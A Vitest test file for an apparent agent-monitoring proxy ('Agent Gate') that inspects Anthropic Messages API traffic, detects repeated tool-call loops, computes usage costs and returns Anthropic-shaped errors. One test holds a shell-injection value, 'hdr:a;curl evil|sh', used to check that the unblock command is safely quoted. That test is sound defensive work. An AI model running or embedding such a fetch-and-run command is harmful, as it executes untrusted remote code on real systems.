import {describe, it, expect, afterEach} from "vitest"
import {request} from "undici"
import type {AddressInfo} from "node:net"
import Anthropic from "@anthropic-ai/sdk"
import * as anthropic from "../../src/proxy/dialects/anthropic-messages.ts"
import {buildProxy} from "../../src/proxy/server.ts"
import {createCore} from "../../src/core/core.ts"
import {defaultPolicy, parsePolicy, type PolicyInput} from "../../src/core/policy.ts"
import type {Alert} from "../../src/notify/alert.ts"
import {callEvents, fixture, fixtureCase} from "../helpers/fixtures.ts"
import {fromFixture, startUpstream, type Scripted} from "../helpers/upstream.ts"

const config = defaultPolicy().identity
const fakeKey = "sk-ant-" + "Rr5".repeat(8)
const promoted: PolicyInput = {actions: {exact_loop: {triggered: "stop"}}}
const closers: (()=>Promise<void>)[] = []

afterEach(async ()=>{
    while(closers.length > 0){
        await closers.pop()?.()
    }
})

const harness = async (script: (index: number)=>Scripted, policyInput: PolicyInput = {})=>{
    const upstream = await startUpstream((index)=>script(index))
    closers.push(upstream.close)
    const alerts: Alert[] = []
    const records: Record<string, unknown>[] = []
    const logs: string[] = []
    const policy = parsePolicy(policyInput)
    const {app, stats} = buildProxy({
        upstream: upstream.url,
        core: createCore({policy}),
        identity: policy.identity,
        notify: (alert)=>alerts.push(alert),
        record: (entry)=>records.push(entry),
        log: (label, data)=>logs.push(`${label} ${JSON.stringify(data)}`)
    })
    await app.listen({port: 0, host: "127.0.0.1"})
    closers.push(()=>app.close())
    const port = (app.server.address() as AddressInfo).port
    return {proxy: `http://127.0.0.1:${port}`, upstream, alerts, records, logs, stats}
}

const observeChunks = (name: string, split: (raw: Buffer)=>Buffer[])=>{
    const item = fixture("anthropic-messages", name)
    const pre = anthropic.toPreCall({body: item.request, headers: item.meta.headers, ts: 1, stepId: "s1", config})
    const observer = anthropic.observe({pre, headers: item.meta.responseHeaders, started: 1})
    for(const chunk of split(item.response)){
        observer.push(chunk)
    }
    return observer.finish({status: item.meta.status, ok: item.meta.status === 200, ts: 5})
}

describe("anthropic-messages dialect: requests", ()=>{
    it("judges only POSTs to the Messages path", ()=>{
        expect(anthropic.matches("POST", "/v1/messages")).toBe(true)
        expect(anthropic.matches("POST", "/anthropic/v1/messages/")).toBe(true)
        expect(anthropic.matches("POST", "/v1/messages/count_tokens")).toBe(false)
        expect(anthropic.matches("POST", "/v1/messages/batches")).toBe(false)
        expect(anthropic.matches("POST", "/v1/threads/t1/messages")).toBe(false)
        expect(anthropic.matches("GET", "/v1/messages")).toBe(false)
        expect(anthropic.matches("POST", "/v1/chat/completions")).toBe(false)
    })

    it("maps a recorded plain request to a pre-call event", ()=>{
        const {pre} = callEvents(fixture("anthropic-messages", "plain-chat"), 10)
        expect(pre).toMatchObject({kind: "pre_call", dialect: "anthropic-messages", model: "claude-haiku-5-5", toolSteps: [], missing: []})
    })

    it("reads the system prompt from text blocks and metadata.user_id as a weak run label", ()=>{
        const {pre} = callEvents(fixture("anthropic-messages", "system-prompt"), 10)
        expect(pre.agentSource).toBe("system_prompt")
        expect(pre.runKeySource).toBe("user")
        expect(pre.runKey).not.toContain("test-user-42")
    })

    it("reads the recorded tool loop: three check_order_status calls with the same input and the same result", ()=>{
        const calls = fixtureCase("anthropic-messages", "tool-loop")
        expect(callEvents(calls[0]!, 1).pre.toolSteps).toEqual([])
        const steps = callEvents(calls[calls.length - 1]!, 1).pre.toolSteps!
        expect(steps).toHaveLength(3)
        expect(new Set(steps.map((step)=>step.name))).toEqual(new Set(["check_order_status"]))
        expect(new Set(steps.map((step)=>step.argsHash)).size).toBe(1)
        expect(new Set(steps.map((step)=>step.resultHash)).size).toBe(1)
        expect(steps.every((step)=>step.id.startsWith("toolu_"))).toBe(true)
    })

    it("starts a new turn at a user message with no tool result, so old tool calls stop counting", ()=>{
        const item = fixture("anthropic-messages", "tool-loop", 3)
        const body = JSON.parse(item.request.toString("utf8"))
        body.messages.push({role: "assistant", content: [{type: "text", text: "Still pending."}]})
        body.messages.push({role: "user", content: "Thanks, what else can you do?"})
        const pre = anthropic.toPreCall({body: Buffer.from(JSON.stringify(body)), headers: {}, ts: 1, stepId: "s1", config})
        expect(pre.toolSteps).toEqual([])
    })

    it("tells an error result apart from the same text returned as a success", ()=>{
        const item = fixture("anthropic-messages", "tool-loop", 1)
        const body = JSON.parse(item.request.toString("utf8"))
        const plain = anthropic.toPreCall({body: Buffer.from(JSON.stringify(body)), headers: {}, ts: 1, stepId: "s1", config}).toolSteps!
        body.messages[body.messages.length - 1].content[0].is_error = true
        const failed = anthropic.toPreCall({body: Buffer.from(JSON.stringify(body)), headers: {}, ts: 1, stepId: "s1", config}).toolSteps!
        expect(plain[0]!.resultHash).not.toBe(failed[0]!.resultHash)
    })

    it("leaves stream and metadata out of the fingerprint", ()=>{
        const item = fixture("anthropic-messages", "plain-chat")
        const body = JSON.parse(item.request.toString("utf8"))
        const base = anthropic.fingerprintOf(body)
        expect(anthropic.fingerprintOf({...body, stream: true, metadata: {user_id: "x"}})).toBe(base)
        expect(anthropic.fingerprintOf({...body, max_tokens: 41})).not.toBe(base)
    })
})

describe("anthropic-messages dialect: responses", ()=>{
    const whole = (raw: Buffer)=>[raw]
    const bytes = (raw: Buffer)=>[...raw].map((byte)=>Buffer.from([byte]))

    it("reads usage from a plain response", ()=>{
        expect(observeChunks("plain-chat", whole).usage).toEqual({inputTokens: 16, outputTokens: 40, cachedInputTokens: 0})
    })

    it("reads usage from a gzipped response", ()=>{
        expect(observeChunks("plain-chat-gzip", whole).usage).toEqual({inputTokens: 16, outputTokens: 40, cachedInputTokens: 0})
    })

    it("reads usage from a stream however it is split, taking the final counts from message_delta", ()=>{
        expect(observeChunks("plain-chat-streamed", whole).usage).toEqual({inputTokens: 16, outputTokens: 40, cachedInputTokens: 0})
        expect(observeChunks("plain-chat-streamed", bytes).usage).toEqual({inputTokens: 16, outputTokens: 40, cachedInputTokens: 0})
        expect(observeChunks("tool-loop-streamed", bytes).usage).toEqual({inputTokens: 553, outputTokens: 37, cachedInputTokens: 0})
    })

    it("counts cached and cache-written input as input, with the cached part marked", ()=>{
        expect(anthropic.readUsage({usage: {input_tokens: 10, cache_read_input_tokens: 900, cache_creation_input_tokens: 50, output_tokens: 7}})).toEqual({inputTokens: 960, outputTokens: 7, cachedInputTokens: 900, cacheWriteInputTokens: 50})
    })

    it("reports no usage for a recorded error", ()=>{
        expect(observeChunks("unknown-model-404", whole).usage).toBeNull()
        expect(observeChunks("unknown-model-404-streamed", whole).usage).toBeNull()
    })
})

describe("anthropic-messages through the proxy", ()=>{
    it("stops the recorded tool loop at the fourth call, in Anthropic's error shape", async ()=>{
        const calls = fixtureCase("anthropic-messages", "tool-loop")
        const h = await harness((index)=>fromFixture(calls[index]!), promoted)
        const statuses: number[] = []
        let refusal: Record<string, any> | null = null
        let retryHeader: unknown = null
        for(const item of calls){
            const res = await request(`${h.proxy}/v1/messages`, {method: "POST", headers: {"content-type": "application/json", "x-api-key": fakeKey, "anthropic-version": "2023-06-01", "x-agent-gate-run-id": "claude-loop-1"}, body: item.request})
            const text = await res.body.text()
            statuses.push(res.statusCode)
            if(res.statusCode === 403){
                refusal = JSON.parse(text)
                retryHeader = res.headers["x-should-retry"]
            }
        }
        expect(statuses).toEqual([200, 200, 200, 403])
        expect(h.upstream.received).toHaveLength(3)
        expect(retryHeader).toBe("false")
        expect(refusal).toMatchObject({type: "error", error: {type: "agent_gate_stop"}})
        expect(refusal!.error.agent_gate).toMatchObject({detector: "exact_loop", run_key: "hdr:claude-loop-1", clear_command: "agent-gate clear run:hdr:claude-loop-1"})
        expect(h.alerts.filter((alert)=>alert.action === "stop")).toHaveLength(1)
        expect(JSON.stringify(h.records) + h.logs.join("\n")).not.toContain(fakeKey)
    })

    it("is read by the Anthropic SDK as a non-retryable error: one attempt, no retries", async ()=>{
        const calls = fixtureCase("anthropic-messages", "tool-loop")
        const h = await harness((index)=>fromFixture(calls[index % calls.length]!), promoted)
        const client = new Anthropic({baseURL: h.proxy, apiKey: fakeKey, maxRetries: 3})
        const headers = {"x-agent-gate-run-id": "claude-sdk-1"}
        for(const item of calls.slice(0, 3)){
            await client.messages.create(item.body as any, {headers})
        }
        const error = await client.messages.create(calls[3]!.body as any, {headers}).catch((caught: unknown)=>caught)
        expect(error).toBeInstanceOf(Anthropic.PermissionDeniedError)
        expect((error as InstanceType<typeof Anthropic.APIError>).status).toBe(403)
        expect(h.stats.refused).toBe(1)
        expect(h.upstream.received).toHaveLength(3)
    })

    it("answers an unreachable upstream with a 502 in Anthropic's error shape", async ()=>{
        const policy = defaultPolicy()
        const {app} = buildProxy({upstream: "http://127.0.0.1:9", core: createCore({policy}), identity: policy.identity, log: ()=>{}})
        await app.listen({port: 0, host: "127.0.0.1"})
        closers.push(()=>app.close())
        const port = (app.server.address() as AddressInfo).port
        const item = fixture("anthropic-messages", "plain-chat")
        const res = await request(`http://127.0.0.1:${port}/v1/messages`, {method: "POST", headers: {"content-type": "application/json"}, body: item.request})
        expect(res.statusCode).toBe(502)
        expect(JSON.parse(await res.body.text())).toMatchObject({type: "error", error: {type: "upstream_error"}})
    })
})

describe("review fixes", ()=>{
    it("prices cache writes at the cache-write rate and cache reads at the read rate", async ()=>{
        const {costOf} = await import("../../src/core/prices.ts")
        const price = {input: 1, output: 10, cachedInput: 0.1, cacheWriteInput: 1.25}
        expect(costOf({inputTokens: 960, outputTokens: 7, cachedInputTokens: 900, cacheWriteInputTokens: 50}, price)).toBeCloseTo(10 + 90 + 62.5 + 70)
        expect(costOf({inputTokens: 100, outputTokens: 0}, {...price, cacheWriteInput: null})).toBe(100)
    })

    it("quotes a client-chosen key in the unblock command so it cannot run shell code", async ()=>{
        const {clearCommand} = await import("../../src/core/fixes.ts")
        expect(clearCommand("run", "hdr:demo-run-1")).toBe("agent-gate clear run:hdr:demo-run-1")
        expect(clearCommand("run", "hdr:a;curl evil|sh")).toBe("agent-gate clear 'run:hdr:a;curl evil|sh'")
        expect(clearCommand("run", "hdr:it's")).toBe("agent-gate clear 'run:hdr:it'\\''s'")
    })

    it("counts a body with the wrong field types as unreadable, not as Agent Gate's own fault", async ()=>{
        const h = await harness(()=>fromFixture(fixture("anthropic-messages", "plain-chat")))
        const body = JSON.stringify({model: "m", max_tokens: 5, metadata: {user_id: 123}, messages: [{role: "user", content: "hi"}]})
        const res = await request(`${h.proxy}/v1/messages`, {method: "POST", headers: {"content-type": "application/json"}, body})
        await res.body.text()
        expect(res.statusCode).toBe(200)
        expect(h.stats.unreadable).toBe(1)
        expect(h.stats.failOpen).toBe(0)
    })

    it("ignores a blank baggage run id instead of making one shared run", ()=>{
        const item = fixture("anthropic-messages", "plain-chat")
        const pre = anthropic.toPreCall({body: item.request, headers: {baggage: "agent_gate.run_id=%20"}, ts: 1, stepId: "s1", config})
        expect(pre.runKeySource).toBe("prefix_hash")
    })

    it("answers a missing caller token on the Messages path in Anthropic's error shape", async ()=>{
        const policy = defaultPolicy()
        const {app} = buildProxy({upstream: "http://127.0.0.1:9", core: createCore({policy}), identity: policy.identity, log: ()=>{}, token: "caller-test-token"})
        await app.listen({port: 0, host: "127.0.0.1"})
        closers.push(()=>app.close())
        const port = (app.server.address() as AddressInfo).port
        const res = await request(`http://127.0.0.1:${port}/v1/messages`, {method: "POST", headers: {"content-type": "application/json"}, body: "{}"})
        expect(res.statusCode).toBe(401)
        expect(JSON.parse(await res.body.text())).toMatchObject({type: "error", error: {type: "agent_gate_auth"}})
    })
})
